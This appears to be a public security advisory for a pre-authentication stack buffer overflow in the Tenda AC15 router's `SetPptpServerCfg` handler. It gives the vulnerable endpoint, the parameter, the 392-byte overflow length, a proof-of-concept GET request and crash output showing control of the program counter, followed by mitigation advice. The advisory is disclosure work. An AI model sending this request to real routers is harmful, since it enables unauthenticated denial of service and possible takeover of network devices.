# Tenda AC15 — Pre-Authentication Stack Buffer Overflow in `SetPptpServerCfg` (`startIp` / `endIp`)

| Field | Value |
|---|---|
| **Product** | Tenda AC15 (AC1900 wireless router) |
| **Firmware** | V15.03.05.19 |
| **Platform** | ARM32 little-endian, uClibc |
| **Vulnerability class** | CWE-121 — Stack-based Buffer Overflow |
| **Related weakness** | CWE-306 — Missing Authentication for Critical Function |
| **CVSS v3.1** | `CVSS:3.1/AV:A/AC:L/PR:N/UI:N/S:U/C:N/I:H/A:H` = **8.1 (High)** |
| **Authentication required** | None |
| **Attack vector** | Adjacent network (HTTP management interface) |
| **Impact** | Saved return address control (`pc = 0x41414140`) and denial of service of the root httpd |
| **Status** | Confirmed (vendor httpd under qemu-arm-static) |
| **CVE ID** | *Submitted — VulDB entry (2026-12-17)* |
| **Disclosure** | Public advisory (this repository) |

> **Cross-model note.** Same `formSetPPTPServer` code family as CVE24 (AC18) and CVE25
> (AC6); identical 384/392-byte boundary and marker PC.

---

## 0. Repository layout

| Path | Content |
|---|---|
| `README.md` | This advisory |
| `poc/setpptpserver_overflow.py` | Sends the control and overflow requests |
| `evidence/terminal-ac15-pptp.png` | Terminal capture of control / boundary / trigger |

---

## 1. Summary

`/goform/SetPptpServerCfg/x.jpg` is reachable without a session cookie.
`formSetPPTPServer` parses `startIp` and `endIp` into a **384-byte** stack buffer.
A 384-byte value reaches the saved frame (`si_addr=NULL`); 392 bytes sets the saved
return address to `0x41414140`. `httpd` has no stack canary.

## 2. Affected components

| Item | Value |
|---|---|
| Handler | `formSetPPTPServer` |
| Buffer | 384-byte stack buffer; saved `lr` reachable at 392 bytes |

## 3. Proof of concept

```
GET /goform/SetPptpServerCfg/x.jpg?startIp=<392 bytes>&endIp=192.168.0.20
```

Observed (vendor httpd, qemu-arm-static):

```
control    192.168.0.10   http=200  alive=yes
boundary   A*384          http=200  alive=no   si_addr=NULL
trigger    A*392          http=200  alive=no   si_addr=0x41414140
```

## 4. Impact

- Unauthenticated stack corruption in the root web server.
- Saved return address / program counter control.
- Denial of service of the management plane.
- No ROP chain or code execution was constructed.

## 5. Mitigation

- Restrict the management interface to a trusted LAN.
- Vendor fix pending: bound the conversions (width limits), validate the address
  format, and require authentication for `SetPptpServerCfg`.

## 6. Evidence and limitations

- Dynamic: control / boundary / trigger runs on the vendor `httpd`.
- Not exercised: physical hardware, WAN-side reachability, ROP beyond the marker PC.

## 7. Timeline

- 2026-12-17 — reproduced; advisory prepared and submitted.

## 8. Credit

Liu Puzhennan (@qwq-nm), Chen Hui.

## 9. License

MIT — see `LICENSE`.

## Figures

![Figure 1](evidence/terminal-ac15-pptp.png)

*Figure 1 — AC15 control alive; 384 hits saved frame; 392 => pc=0x41414140.*
